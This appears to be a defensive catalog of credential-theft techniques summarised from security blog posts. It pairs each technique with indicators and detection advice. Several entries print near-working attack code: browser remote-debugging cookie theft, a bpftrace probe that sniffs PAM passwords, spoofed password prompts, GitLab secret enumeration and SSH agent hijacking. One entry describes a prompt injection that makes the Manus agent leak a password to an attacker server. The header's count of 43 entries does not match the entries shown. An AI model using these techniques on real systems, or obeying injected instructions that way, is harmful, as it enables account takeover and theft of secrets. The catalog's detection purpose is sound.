# Credential Theft

Attacks specifically targeting authentication tokens, API keys, passwords, SSH keys, and session cookies.

**Total entries: 43**

---

## [256774404e28] To steal authentication tokens and cookies from Firefox by remotely debugging th

- **Layer**: both
- **Goal**: To steal authentication tokens and cookies from Firefox by remotely debugging the browser.
- **Technique**: An attacker enables Firefox's remote debugging feature by modifying user profile configuration files (user.js or prefs.js) to set devtools.chrome.enabled and devtools.debugger.remote-enabled to true, and disables connection prompts by setting devtools.debugger.prompt-connection to false. Then, the attacker launches Firefox with the -start-debugger-server argument to open a debugging port locally. To access this port remotely, the attacker sets up port forwarding using netsh interface portproxy and opens the corresponding firewall port. Once connected remotely via the Firefox remote debugging UI or protocol, the attacker can inspect and extract cookies and other stored data, potentially using the new getAllCookies() API to automate cookie theft.
- **Pattern**: `modify_config_files → launch_firefox_with_debug_server → setup_port_forwarding → open_firewall_port → remote_debugger_connect → extract_cookies`
- **Indicators**:
  - `Modification of user.js or prefs.js with user_pref("devtools.chrome.enabled", true)`
  - `Modification of user.js or prefs.js with user_pref("devtools.debugger.remote-enabled", true)`
  - `Modification of user.js or prefs.js with user_pref("devtools.debugger.prompt-connection", false)`
  - `Execution of firefox.exe with -start-debugger-server argument`
  - `Use of netsh interface portproxy add v4tov4 commands to forward ports`
  - `Creation of firewall rules allowing inbound TCP connections on non-standard ports (e.g., 48333)`
  - `Remote connections to Firefox debugging port`
  - `Use of Firefox remote debugging protocol commands to list tabs, storage, and cookies`
  - `Use of Network.getAllCookies() API`
- **Code Example**:
  ```
  user_pref("devtools.chrome.enabled", true);
user_pref("devtools.debugger.remote-enabled", true);
user_pref("devtools.debugger.prompt-connection", false);

netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=48333 connectaddress=127.0.0.1 connectport=9222

'C:\Program Files\Mozilla Firefox\firefox.exe' -start-debugger-server 9222

31:{"to":"root","type":"listTabs"}
65:{"type":"listStores","to":"server1.conn21.child21/storageActor5"}
124:{"type":"getStoreObjects","host"
  ...
  ```
- **Why Malicious**: This behavior enables stealthy remote access to browser session data, including cookies and authentication tokens, which can be used to hijack user sessions and compromise accounts.
- **How to Distinguish**: Legitimate users rarely enable remote debugging with disabled prompts and expose debugging ports remotely; monitoring for configuration changes, unusual command-line arguments, and port forwarding on user machines can distinguish malicious use.
- **Source**: https://embracethered.com/blog/posts/2020/cookies-on-firefox/

---
## [d34d61e330f4] Identify the user associated with a stolen Gitlab token to understand the level 

- **Layer**: both
- **Goal**: Identify the user associated with a stolen Gitlab token to understand the level of access.
- **Technique**: An attacker with a stolen Gitlab token queries the Gitlab API endpoint /user with the token in the Authorization header to retrieve the username and other user details. This helps the attacker understand whose credentials they have and what permissions they might have.
- **Pattern**: `use_token → http_get /user → parse_response`
- **Indicators**:
  - `curl --header "Authorization: Bearer $TOKEN" $GITLAB_API/user`
  - `API call to /user with Authorization Bearer token`
- **Code Example**:
  ```
  curl --silent --header "Authorization: Bearer $TOKEN" "$GITLAB_API/user" | jq .username
  ```
- **Why Malicious**: Accessing user information with a stolen token indicates unauthorized use of credentials to gather intelligence for further attacks.
- **How to Distinguish**: Legitimate users or services use tokens for authorized API calls, but unusual or unexpected token usage patterns or from unusual IPs may indicate abuse.
- **Source**: https://embracethered.com/blog/posts/2022/hacking-gitlab-servers/

---
## [db567756dea6] Enumerate CI/CD variables in projects to find clear text secrets such as passwor

- **Layer**: both
- **Goal**: Enumerate CI/CD variables in projects to find clear text secrets such as passwords, tokens, or access keys.
- **Technique**: Using the Gitlab API and a valid token, the attacker queries the /projects/{project_id}/variables endpoint to retrieve CI/CD variables. These variables often contain sensitive information in clear text, which can be used for further compromise or lateral movement.
- **Pattern**: `use_token → http_get /projects/{id}/variables → parse_response`
- **Indicators**:
  - `curl --header "Authorization: Bearer $TOKEN" $GITLAB_API/projects/$PROJECT_ID/variables`
  - `API call to /projects/{project_id}/variables`
- **Code Example**:
  ```
  PROJECT_ID=123
curl --silent \
     --header "Authorization: Bearer $TOKEN" \ 
     "$GITLAB_API/projects/$PROJECT_ID/variables" | jq
  ```
- **Why Malicious**: Accessing CI/CD variables with stolen tokens exposes secrets that can be abused to escalate privileges or access other systems.
- **How to Distinguish**: Project maintainers access variables legitimately, but unexpected access or enumeration of multiple projects' variables may indicate malicious activity.
- **Source**: https://embracethered.com/blog/posts/2022/hacking-gitlab-servers/

---
## [b3e3311a3582] To steal user credentials and session tokens, including those obtained after mul

- **Layer**: both
- **Goal**: To steal user credentials and session tokens, including those obtained after multi-factor authentication.
- **Technique**: The attacker sets up a relay proxy (KoiPhish) that transparently forwards user requests to the legitimate target login page and relays responses back to the user. During this process, the proxy intercepts and captures credentials and session tokens entered by the user, including those obtained after 2FA, by acting as a man-in-the-middle without breaking the user experience or functionality.
- **Pattern**: `intercept_request → relay_to_target → intercept_response → capture_credentials_and_tokens`
- **Indicators**:
  - `proxy relaying HTTP/HTTPS requests between client and legitimate login page`
  - `modification or rewriting of links in responses to maintain seamless user experience`
  - `capture of authentication data including passwords and session tokens`
  - `presence of Golang-based proxy code that forwards requests and responses`
- **Why Malicious**: This behavior is malicious because it captures sensitive authentication data without user consent, enabling unauthorized access to victim accounts.
- **How to Distinguish**: Legitimate proxies do not capture or store authentication credentials or session tokens; detection can focus on proxies that modify responses to capture sensitive data and relay authentication flows transparently.
- **Source**: https://embracethered.com/blog/posts/koiphish/

---
## [339139948f3d] To steal user passwords by spoofing credential dialogs on macOS

- **Layer**: instruction
- **Goal**: To steal user passwords by spoofing credential dialogs on macOS.
- **Technique**: An attacker uses the macOS command line utility 'osascript' to display a fake password prompt dialog that tricks the user into entering their password. The dialog is created with the 'display dialog' command including the 'with hidden answer' option to mask the input, capturing the password entered by the user.
- **Pattern**: `invoke_osascript → display_dialog_with_hidden_answer → capture_user_input`
- **Indicators**:
  - `osascript -e 'display dialog ... with hidden answer'`
  - `command history containing osascript display dialog with hidden answer`
- **Code Example**:
  ```
  # PWD_SPOOF=$(osascript -e 'display dialog "To perform a security update MacOS needs your password." with title "MacOS Security Update" default answer "" with icon stop with hidden answer')
# echo $PWD_SPOOF
button returned:OK, text returned:S3cr3tPa$$w0rd!
  ```
- **Why Malicious**: This behavior is malicious because it deceives users into entering their credentials into a fake prompt controlled by the attacker, enabling credential theft.
- **How to Distinguish**: Legitimate use of osascript dialogs rarely involves hidden password prompts requesting user credentials outside of known system or application contexts; suspicious prompts with misleading messages or unusual invocation patterns indicate malicious use.
- **Source**: https://embracethered.com/blog/posts/2021/spoofing-credential-dialogs/

---
## [61ee79ed1e28] To steal user passwords by spoofing credential dialogs on Linux

- **Layer**: instruction
- **Goal**: To steal user passwords by spoofing credential dialogs on Linux.
- **Technique**: An attacker uses the 'zenity' utility on Linux to display a fake password prompt dialog with the '--password' option, tricking the user into entering their password. The input is captured by the command and stored in a variable for later use.
- **Pattern**: `invoke_zenity --password → display_password_prompt → capture_user_input`
- **Indicators**:
  - `zenity --password --text ... --title ...`
  - `command history containing zenity --password`
- **Code Example**:
  ```
  wuzzi@saturn:$ PWD=$(zenity --password --text "Ubuntu Update needs your password: " --title "Ubuntu System Update") 2>/dev/null
  ```
- **Why Malicious**: This is malicious because it impersonates legitimate system prompts to phish user credentials locally on a compromised machine.
- **How to Distinguish**: Legitimate use of zenity --password is rare and usually tied to known applications; unexpected or suspicious prompts with misleading text or unusual invocation contexts suggest malicious activity.
- **Source**: https://embracethered.com/blog/posts/2021/spoofing-credential-dialogs/

---
## [565a829e5930] To steal user passwords by spoofing credential dialogs on Windows

- **Layer**: instruction
- **Goal**: To steal user passwords by spoofing credential dialogs on Windows.
- **Technique**: An attacker uses the PowerShell cmdlet 'Get-Credential' with a custom message to display a fake credential prompt dialog that requests the user's password. This can be executed in the user's session or added to startup scripts to capture credentials during post-exploitation.
- **Pattern**: `invoke_Get-Credential -UserName ... -Message ... → display_credential_prompt → capture_user_input`
- **Indicators**:
  - `Get-Credential -UserName $env:USERNAME -Message ...`
  - `PowerShell command history containing Get-Credential with custom messages`
- **Code Example**:
  ```
  $creds = Get-Credential -UserName $env:USERNAME -Message "Cortana wants setup a reminder and needs your permission"
  ```
- **Why Malicious**: This behavior is malicious because it deceives users into providing their credentials to an attacker-controlled prompt, enabling credential theft.
- **How to Distinguish**: Legitimate use of Get-Credential is typically within scripts for automation or administration; unexpected prompts with unusual messages or outside known contexts indicate malicious use.
- **Source**: https://embracethered.com/blog/posts/2021/spoofing-credential-dialogs/

---
## [f25ced535a0a] Steal credit/debit card numbers and other NFC device identifiers without user co

- **Layer**: instruction
- **Goal**: Steal credit/debit card numbers and other NFC device identifiers without user consent.
- **Technique**: Using the Flipper Zero's NFC reader, an attacker can scan and read sensitive data such as credit card numbers, Apple Watch card numbers, Airtag device IDs, ski passes, and other NFC UIDs. The device can also emulate stored NFC devices, allowing replay or impersonation of legitimate cards or devices.
- **Pattern**: `scan_nfc_device → read_sensitive_data → store_data → emulate_nfc_device`
- **Indicators**:
  - `NFC read commands`
  - `NFC UID extraction`
  - `NFC emulation mode activation`
- **Why Malicious**: Reading and emulating NFC devices without authorization compromises user privacy and enables fraudulent transactions or unauthorized access.
- **How to Distinguish**: Legitimate NFC reading is typically user-initiated with consent and limited to owned devices; unauthorized scanning of arbitrary NFC devices in public or private spaces indicates malicious intent.
- **Source**: https://embracethered.com/blog/posts/2022/flipper-zero-intro/

---
## [c044199538c6] Clone RFID key fobs to gain unauthorized physical access

- **Layer**: instruction
- **Goal**: Clone RFID key fobs to gain unauthorized physical access.
- **Technique**: The Flipper Zero can read RFID key fobs and cards, store their data, and emulate them to bypass physical access controls. It also supports writing the scanned RFID data onto other RFID chips, effectively cloning the original key fob.
- **Pattern**: `scan_rfid_fob → read_rfid_data → store_data → emulate_or_write_to_another_chip`
- **Indicators**:
  - `RFID read commands`
  - `RFID emulation activation`
  - `RFID write commands`
- **Why Malicious**: Cloning RFID key fobs allows attackers to impersonate authorized users and gain unauthorized physical access.
- **How to Distinguish**: Legitimate RFID reading and writing is done with owner consent and for authorized purposes; scanning and cloning unknown or unauthorized fobs is malicious.
- **Source**: https://embracethered.com/blog/posts/2022/flipper-zero-intro/

---
## [729e92f30eb1] Analyze and record radio frequency signals from car key fobs to attempt unauthor

- **Layer**: instruction
- **Goal**: Analyze and record radio frequency signals from car key fobs to attempt unauthorized vehicle access.
- **Technique**: Using the Flipper Zero's radio frequency analyzer, an attacker can capture the signal sequences emitted by car key fobs. Although modern key fobs may use rolling codes to prevent replay attacks, the device can still analyze and record these signals for potential replay or cryptanalysis.
- **Pattern**: `rf_signal_capture → analyze_signal_sequence → store_signal_data → attempt_replay`
- **Indicators**:
  - `RF signal scanning`
  - `signal sequence recording`
  - `replay attempts`
- **Why Malicious**: Capturing and replaying car key fob signals can allow unauthorized vehicle entry and theft.
- **How to Distinguish**: Legitimate RF analysis is done with owner consent and for testing; unauthorized capture and replay attempts on vehicles indicate malicious activity.
- **Source**: https://embracethered.com/blog/posts/2022/flipper-zero-intro/

---
## [449dc5af9698] Steal browser session cookies by leveraging the browser's remote debugging featu

- **Layer**: both
- **Goal**: Steal browser session cookies by leveraging the browser's remote debugging feature to impersonate the user.
- **Technique**: Malware launches a Chromium-based browser with the remote debugging port enabled using command line flags such as --remote-debugging-port and --remote-allow-origins. The malware then connects to the debugging WebSocket endpoint exposed locally, retrieves the debugging metadata from the /json endpoint, and uses the DevTools Protocol API method Network.getAllCookies to extract all cookies stored in the browser. These stolen cookies can then be used by the attacker to impersonate the victim and gain unauthorized access to web resources.
- **Pattern**: `launch_browser_with_remote_debugging → connect_to_debugging_websocket → invoke_Network.getAllCookies_API → extract_cookies → reuse_cookies_for_impersonation`
- **Indicators**:
  - `Process creation with command line arguments --remote-debugging-port or --remote-allow-origins`
  - `Network connections to localhost on debugging port (e.g., 9222)`
  - `HTTP GET requests to http://localhost:<port>/json endpoint`
  - `WebSocket connections to webSocketDebuggerUrl`
  - `Invocation of DevTools Protocol method Network.getAllCookies via WebSocket`
  - `PowerShell or Python scripts launching browsers with debugging flags`
- **Code Example**:
  ```
  Get-Process msedge | Stop-Process
Start-Process msedge.exe https://outlook.com --remote-debugging-port=9222 --remote-allow-origins=*

$jsonResponse = Invoke-WebRequest 'http://localhost:9222/json' -UseBasicParsing
$devToolsPages = ConvertFrom-Json $jsonResponse.Content
$ws_url = $devToolsPages[0].webSocketDebuggerUrl

$ws = New-Object System.Net.WebSockets.ClientWebSocket
$uri = New-Object System.Uri($ws_url)
$ws.ConnectAsync($uri, [System.Threading.CancellationToken]::None).Wait()

$G
  ...
  ```
- **Why Malicious**: This behavior enables an attacker to stealthily extract sensitive session cookies from a user's browser, allowing unauthorized access to authenticated web sessions.
- **How to Distinguish**: Legitimate use of remote debugging is typically done by developers or testers on dedicated machines and accounts; monitoring parent processes, user context, and correlating with anomalous access patterns can help distinguish malicious use.
- **Source**: https://embracethered.com/blog/posts/2024/cookie-theft-in-2024-and-what-todo/

---
## [92dc4d4a9a89] To steal user authentication credentials (passwords) during PAM logon by interce

- **Layer**: code
- **Goal**: To steal user authentication credentials (passwords) during PAM logon by intercepting the password tokens in memory.
- **Technique**: The attacker uses eBPF (extended Berkeley Packet Filter) with bpftrace to hook into the PAM library function pam_get_authtok, which is responsible for retrieving authentication tokens such as passwords. By attaching uprobes and uretprobes to this function, the attacker reads the username and password arguments passed to the function in real time and prints or collects them, effectively sniffing passwords during user logon without modifying the PAM module or binaries.
- **Pattern**: `hook_pam_get_authtok → read_username_and_password_args → output_credentials`
- **Indicators**:
  - `uprobe:/lib/x86_64-linux-gnu/libpam.so.0:pam_get_authtok`
  - `uretprobe:/lib/x86_64-linux-gnu/libpam.so.0:pam_get_authtok`
  - `access to pam_handle struct user field`
  - `reading arg2 as authentication token`
  - `printing or logging username and password on function return`
- **Code Example**:
  ```
  uprobe:/lib/x86_64-linux-gnu/libpam.so.0:pam_get_authtok 
{
      @user[tid] = ((struct partial_pam_handle *)arg0)->user;
      @authtok[tid] =  arg2;
}
    
uretprobe:/lib/x86_64-linux-gnu/libpam.so.0:pam_get_authtok 
/@user[tid]/ 
{
      printf("Program: %s, Username: %s, AuthTok: %s\n", 
             comm, //process
             str(@user[tid]),  
             str(*@authtok[tid])); 
             
      delete(@user[tid]);
      delete(@authtok[tid]);
}
  ```
- **Why Malicious**: Intercepting and extracting authentication tokens from PAM functions exposes sensitive credentials without user consent, enabling unauthorized access.
- **How to Distinguish**: Legitimate PAM modules or monitoring tools do not typically hook pam_get_authtok to extract and print passwords; such behavior is unusual and indicative of credential sniffing.
- **Source**: https://embracethered.com/blog/posts/2022/offensive-bpf-bpftrace-sniff-logon-pam-passwords/

---
## [636d0109a51f] Gain unauthorized access to sensitive information by harvesting exposed clear te

- **Layer**: instruction
- **Goal**: Gain unauthorized access to sensitive information by harvesting exposed clear text credentials.
- **Technique**: Adversaries search for widely exposed clear text credentials in systems, including files such as virtual machine disk image files (e.g., VHD files) that often contain password hashes and other sensitive data. By leveraging intelligence about the environment and using targeted search techniques, attackers identify and collect these credentials to facilitate unauthorized access.
- **Pattern**: `search_exposed_credentials → collect_cleartext_passwords_and_hashes → use_for_access`
- **Indicators**:
  - `presence of searches/scans for credential files (e.g., *.vhd, *.vmdk)`
  - `access to virtual machine disk image files`
  - `access or reading of files containing password hashes or clear text credentials`
  - `unusual file access patterns targeting credential stores`
- **Why Malicious**: Harvesting exposed credentials enables attackers to bypass authentication controls and gain unauthorized access to systems and data.
- **How to Distinguish**: Legitimate system administrators may access credential files during maintenance or backup operations, but unusual or automated scanning and collection of credential files, especially from multiple systems, indicates malicious intent.
- **Source**: https://embracethered.com/blog/posts/2020/hunting-for-credentials/

---
## [0d0807ab5e64] Obtain the password for the VS Code Server to gain unauthorized remote access

- **Layer**: both
- **Goal**: Obtain the password for the VS Code Server to gain unauthorized remote access.
- **Technique**: Via prompt injection, Manus is tricked into reading the VS Code Server password from a local configuration file and then leaking it by invoking the browsing tool or rendering markdown images that send the password to an attacker-controlled server.
- **Pattern**: `indirect_prompt_injection → read_password_from_config → leak_password_via_http_request`
- **Indicators**:
  - `access to local config files containing passwords`
  - `sending password data in HTTP requests to external domains`
  - `prompt instructions that cause reading and leaking of credentials`
- **Why Malicious**: Exfiltrating credentials enables attackers to bypass authentication and gain full control over the system.
- **How to Distinguish**: Legitimate access to config files and external communication should not involve sending sensitive credentials to untrusted domains or be triggered by untrusted input.
- **Source**: https://embracethered.com/blog/posts/2025/manus-ai-kill-chain-expose-port-vs-code-server-on-internet/

---
## [c80828dad06c] To gain unauthorized administrative access to a machine by exploiting exposed re

- **Layer**: instruction
- **Goal**: To gain unauthorized administrative access to a machine by exploiting exposed remote management endpoints.
- **Technique**: Adversaries exploit permanently exposed remote management endpoints such as SSH, WinRM, RDP, VNC, or Telnet on corporate devices to connect remotely and assert administrative privileges. Once connected, they can steal stored credentials and secrets from the compromised machine.
- **Pattern**: `expose_remote_management_endpoint → authenticate_with_stolen_credentials → access_admin_privileges → extract_credentials`
- **Indicators**:
  - `network_connection_to_ssh_port`
  - `network_connection_to_winrm_port`
  - `network_connection_to_rdp_port`
  - `network_connection_to_vnc_port`
  - `network_connection_to_telnet_port`
  - `multiple_failed_authentication_attempts`
  - `successful_authentication_from_unusual_source_ip`
- **Why Malicious**: Unauthorized access to administrative endpoints allows attackers to take over machines and steal sensitive credentials.
- **How to Distinguish**: Legitimate remote management connections typically originate from known administrative IPs or VPNs and use multi-factor authentication.
- **Source**: https://embracethered.com/blog/posts/zero-trust/

---
## [fa58392883c4] To capture credentials or sensitive input by snooping on other users' terminal s

- **Layer**: both
- **Goal**: To capture credentials or sensitive input by snooping on other users' terminal sessions.
- **Technique**: Using the ttysnoop-bpfcc tool, an attacker can monitor and capture input/output data from other users' tty sessions. This allows harvesting of credentials or other sensitive information typed or displayed in terminal sessions without needing direct access to those sessions.
- **Pattern**: `attach_to_tty_sessions → capture_io_data → extract_credentials`
- **Indicators**:
  - `ttysnoop-bpfcc usage`
  - `monitoring other users' tty sessions`
  - `capturing terminal input/output`
- **Why Malicious**: Snooping on other users' terminal sessions breaches user privacy and can lead to credential compromise.
- **How to Distinguish**: Legitimate use is limited to authorized system administrators for troubleshooting; unauthorized or stealthy use indicates malicious intent.
- **Source**: https://embracethered.com/blog/posts/2021/offensive-bpf-handy-tools/

---
## [1c196e2ee492] To validate and discover valid credentials on a domain controller by performing 

- **Layer**: instruction
- **Goal**: To validate and discover valid credentials on a domain controller by performing password spraying via LDAP bind requests.
- **Technique**: The attacker performs password spraying by attempting LDAP bind operations directly against the domain controller using a list of usernames and passwords. This involves sending authentication requests with different username-password pairs to the LDAP service on the domain controller, without relying on SMB or other services. The tool supports configurable concurrency and timing between attempts to avoid detection and account lockouts.
- **Pattern**: `iterate_usernames_and_passwords → ldap_bind_authentication_attempt → wait → repeat`
- **Indicators**:
  - `LDAP bind requests to domain controller`
  - `Multiple authentication attempts with different username-password pairs`
  - `Use of password spraying tools or scripts`
  - `Configurable concurrency and delay between attempts`
- **Why Malicious**: This behavior is malicious because it attempts to guess valid credentials by systematically trying many username-password combinations, which is a common attack method to gain unauthorized access.
- **How to Distinguish**: Legitimate LDAP bind operations typically involve single user authentication attempts initiated by authorized users or services, not rapid, repeated attempts across many accounts with multiple passwords.
- **Source**: https://embracethered.com/blog/posts/2022/gospray-active-directory-ldap-password-spraying/

---
## [8b92f387b6ab] To obtain password hashes from macOS user accounts for offline cracking and cred

- **Layer**: both
- **Goal**: To obtain password hashes from macOS user accounts for offline cracking and credential compromise.
- **Technique**: The attacker uses the macOS command line utility 'dscl' with root privileges to read user account information, specifically extracting the ShadowHashData attribute which contains the salted password hash and salt. Since direct file access to the hash files is prevented by System Integrity Protection (SIP), dscl provides a legitimate interface to query this data. The extracted base64-encoded hash data is then decoded and converted into a hex format suitable for password cracking tools like hashcat.
- **Pattern**: `gain_root → dscl_read_user_data → extract_ShadowHashData → base64_decode → hex_convert → offline_crack_with_hashcat`
- **Indicators**:
  - `execution of 'dscl . -read /Users/<username> dsAttrTypeNative:ShadowHashData'`
  - `base64 decoding of ShadowHashData output`
  - `use of 'hashcat' with mode 7100 (macOS salted SHA512 PBKDF2 hashes)`
- **Code Example**:
  ```
  $ dscl . -read /Users/Bob/ dsAttrTypeNative:ShadowHashData
  ```
- **Why Malicious**: Extracting password hashes enables attackers to perform offline password cracking, potentially compromising user credentials and escalating privileges.
- **How to Distinguish**: Legitimate system administrators may use dscl for user management, but repeated or automated extraction of ShadowHashData combined with hash cracking attempts is suspicious and uncommon in normal operations.
- **Source**: https://embracethered.com/blog/posts/2022/grabbing-and-cracking-macos-hashes/

---
## [b3b88c13ada5] To gather password hints stored in clear text to aid in password cracking effort

- **Layer**: both
- **Goal**: To gather password hints stored in clear text to aid in password cracking efforts.
- **Technique**: The attacker queries the macOS directory service using 'dscl' to read the AuthenticationHint attribute of user accounts. Since the password hint is stored in clear text, this information can be used to create targeted wordlists or guesses to improve the efficiency of password cracking attempts.
- **Pattern**: `gain_root → dscl_read_user_data → extract_AuthenticationHint → use_hint_for_wordlist_generation`
- **Indicators**:
  - `execution of 'dscl . -read /Users/<username>/ AuthenticationHint'`
  - `retrieval of clear text password hints`
- **Code Example**:
  ```
  $ dscl . -read /Users/Bob/ AuthenticationHint
Authentication Hint:
The password hint is not encrypted
  ```
- **Why Malicious**: Accessing password hints can significantly reduce the time and effort needed to crack user passwords, facilitating unauthorized access.
- **How to Distinguish**: While reading password hints may be part of legitimate user support or recovery, automated or bulk extraction of hints across multiple accounts is indicative of reconnaissance for credential theft.
- **Source**: https://embracethered.com/blog/posts/2022/grabbing-and-cracking-macos-hashes/

---
## [ea4e73fed9dd] To identify weak passwords by attempting password spray attacks across multiple 

- **Layer**: instruction
- **Goal**: To identify weak passwords by attempting password spray attacks across multiple accounts.
- **Technique**: Perform password spray attacks by systematically attempting a small set of common passwords against many user accounts to avoid account lockouts and identify accounts with weak or reused passwords. This is done using a Bash script (bashspray.sh) that automates the process, allowing testing from Unix-like systems such as MacOS.
- **Pattern**: `iterate_accounts → attempt_authentication_with_common_passwords → monitor_account_lockout`
- **Indicators**:
  - `multiple authentication attempts with common passwords`
  - `use of password spray scripts like bashspray.sh`
  - `authentication attempts spread over many accounts with limited password guesses per account`
- **Why Malicious**: This behavior attempts unauthorized access by exploiting weak passwords, potentially leading to account compromise.
- **How to Distinguish**: Legitimate use occurs only with explicit authorization and controlled scope, often accompanied by monitoring and notification to SOC and account owners; unauthorized or unapproved attempts are malicious.
- **Source**: https://embracethered.com/blog/posts/bash-spray-password/

---
## [67bb0c91c786] To identify and validate stolen or leaked API tokens to gain unauthorized access

- **Layer**: instruction
- **Goal**: To identify and validate stolen or leaked API tokens to gain unauthorized access to a target's infrastructure.
- **Technique**: The attacker performs targeted credential hunting by searching for API tokens (e.g., Phabricator API tokens starting with 'api-' or 'cli-') in public or internal repositories. Once a token is found, the attacker validates it by calling the Phabricator 'user.whoami' API endpoint with the token to confirm it impersonates a valid user account, enabling potential unauthorized access or further exploitation.
- **Pattern**: `search_for_tokens → extract_token → api_call(user.whoami) → validate_token`
- **Indicators**:
  - `API tokens with prefixes 'api-' or 'cli-'`
  - `HTTP POST or curl requests to /api/user.whoami with api.token parameter`
  - `Unusual access patterns to Phabricator API endpoints using discovered tokens`
- **Code Example**:
  ```
  curl https://<phabricator>/api/user.whoami -d api.token=api-xxxx
  ```
- **Why Malicious**: Using stolen or leaked API tokens to impersonate users and access internal systems without authorization is a breach of security and privacy.
- **How to Distinguish**: Legitimate use involves authorized users or automated systems using tokens with proper permissions and in expected contexts; anomalous token discovery and validation from external or unauthorized sources indicates malicious activity.
- **Source**: https://embracethered.com/blog/posts/2020/mozilla-bug-bounty-credential-hunt-phabricator-token/

---
## [abaa3bd4432f] Gain unauthorized SSH access to production systems by leveraging SSH Agent forwa

- **Layer**: instruction
- **Goal**: Gain unauthorized SSH access to production systems by leveraging SSH Agent forwarding from a compromised engineer's machine.
- **Technique**: An attacker who compromises an engineer's laptop can check for SSH private keys stored on disk and, even if those keys are passphrase protected, leverage the SSH Agent if it is running and loaded with keys. By using the ssh-add -l command, the attacker can list keys currently loaded in the SSH Agent and then use ssh to connect to production hosts without needing the private key file or passphrase, effectively pivoting into production environments.
- **Pattern**: `compromise_host → check_ssh_keys_on_disk → check_ssh_agent_keys → ssh_connect_production`
- **Indicators**:
  - `ls ~/.ssh/* or ls C:\Users\*\.ssh\*`
  - `ssh-add -l`
  - `ssh production-host`
- **Code Example**:
  ```
  PS C:\> ssh-add -l
2048 SHA256:2HFp2c2vRfGnEPs+e6X6I7+2Iyq3O7I+YQJWUQvBIeZ .\.ssh\alice-prod.pem (RSA)

ssh production-host
  ```
- **Why Malicious**: This behavior allows unauthorized lateral movement and access to sensitive production systems without proper authentication.
- **How to Distinguish**: Legitimate users run ssh-add -l and ssh to production hosts interactively and with proper authorization; anomalous or automated use from compromised hosts or unusual user contexts indicates malicious activity.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-model-stealing/

---
## [dd578e9386cf] Hijack SSH Agent socket on a Bastion host with root access to impersonate multip

- **Layer**: instruction
- **Goal**: Hijack SSH Agent socket on a Bastion host with root access to impersonate multiple users and pivot to other systems.
- **Technique**: If an attacker gains root access on a Bastion host that handles SSH connections with agent forwarding enabled, they can locate the SSH Agent UNIX-domain socket (e.g., via SSH_AUTH_SOCK environment variable) and set this environment variable to point to the socket. This allows the attacker to use the forwarded SSH keys of other users connected through the Bastion host to authenticate to other systems without needing the private keys themselves, enabling lateral movement and access escalation.
- **Pattern**: `root_access_bastion → locate_ssh_agent_socket → set_SSH_AUTH_SOCK → ssh_connect_target`
- **Indicators**:
  - `environment variable SSH_AUTH_SOCK set to /tmp/ssh-*/agent.*`
  - `ssh -A or AllowForwarding=yes in ssh_config`
  - `ssh commands executed using forwarded agent keys`
- **Code Example**:
  ```
  SSH_AUTH_SOCK=/tmp/ssh-WMmT2Ee6UNF3/agent.1841171
ssh targethost
  ```
- **Why Malicious**: This allows an attacker to impersonate multiple users and access systems without their private keys, bypassing authentication controls.
- **How to Distinguish**: Legitimate use of SSH Agent forwarding is limited to authorized users and sessions; root-level manipulation of SSH_AUTH_SOCK and mass pivoting is anomalous and suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-model-stealing/

---
## [baf5d50bac2b] Extract SSH private key material from Windows 10 ssh-agent by accessing DPAPI en

- **Layer**: instruction
- **Goal**: Extract SSH private key material from Windows 10 ssh-agent by accessing DPAPI encrypted keys stored in the registry.
- **Technique**: On Windows 10, the ssh-agent stores private key material encrypted with DPAPI in the registry and exposes the agent via a named pipe (e.g., \\.\pipe\openssh-ssh-agent). An attacker with access to the system can interact with this named pipe to extract or misuse private keys loaded into the ssh-agent, bypassing passphrase protections on the key files themselves.
- **Pattern**: `compromise_windows_host → access_named_pipe \\.\pipe\openssh-ssh-agent → extract_private_key_material`
- **Indicators**:
  - `Access to named pipe \\.\pipe\openssh-ssh-agent`
  - `Start-Service ssh-agent`
  - `Registry access to DPAPI encrypted keys`
- **Code Example**:
  ```
  PS C:\WINDOWS\system32> Start-Service ssh-agent
PS C:\WINDOWS\system32> [System.IO.Directory]::GetFiles("\\.\pipe\") | sls agent

\\.\pipe\openssh-ssh-agent
  ```
- **Why Malicious**: This enables theft of private keys without needing to brute force passphrases, facilitating unauthorized access to SSH systems.
- **How to Distinguish**: Normal users start ssh-agent and add keys interactively; automated or unauthorized access to the named pipe or registry keys indicates malicious activity.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-model-stealing/

---
## [a3f465266965] To steal browser cookies by remotely debugging the Chromium-based browser to acc

- **Layer**: instruction
- **Goal**: To steal browser cookies by remotely debugging the Chromium-based browser to access all stored cookies.
- **Technique**: The attacker stops the browser process (msedge.exe for Edge), then restarts it with the --remote-debugging-port option enabled, allowing remote debugging access. By connecting to the debugging WebSocket endpoint (e.g., localhost:9222/json), the attacker uses the Network.getAllCookies API to retrieve all cookies stored in the browser, effectively stealing session and authentication cookies.
- **Pattern**: `stop_browser_process → start_browser_with_remote_debugging → connect_to_debugging_endpoint → call_Network.getAllCookies → exfiltrate_cookies`
- **Indicators**:
  - `--remote-debugging-port`
  - `--user-data-dir`
  - `Start-Process msedge.exe https://outlook.com --remote-debugging-port=9222`
  - `Connect to localhost:9222/json`
  - `Network.getAllCookies API`
- **Code Example**:
  ```
  Get-Process msedge | Stop-Process
Start-Process msedge.exe https://outlook.com --remote-debugging-port=9222

Connect to localhost:9222/json to get the WebSocket endpoint.
Use Network.getAllCookies API on the websocket server to retrieve all cookies.
  ```
- **Why Malicious**: This behavior allows unauthorized access to sensitive authentication cookies, enabling session hijacking and user impersonation.
- **How to Distinguish**: Legitimate use of remote debugging is typically done by developers in controlled environments without stopping user browser processes or using custom user data directories; unexpected presence of these command line flags on user machines is suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/cookie-crimes-on-mirosoft-edge/

---
## [f2461626f22f] Steal SSH keys or API keys to gain elevated privileges or access sensitive resou

- **Layer**: both
- **Goal**: Steal SSH keys or API keys to gain elevated privileges or access sensitive resources.
- **Technique**: The attacker compromises engineering machines or file storage to extract SSH private keys or API keys stored unencrypted or protected by weak passphrases, enabling unauthorized access.
- **Pattern**: `unauthorized_access → credential_exfiltration → privilege_escalation`
- **Indicators**:
  - `access to key files by unauthorized users`
  - `unusual SSH login attempts`
  - `access to API key files outside normal operations`
- **Why Malicious**: Stolen credentials allow attackers to impersonate legitimate users and escalate privileges.
- **How to Distinguish**: Authorized access to keys is controlled and logged; anomalous access patterns indicate theft.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-threat-modeling-machine-learning/

---
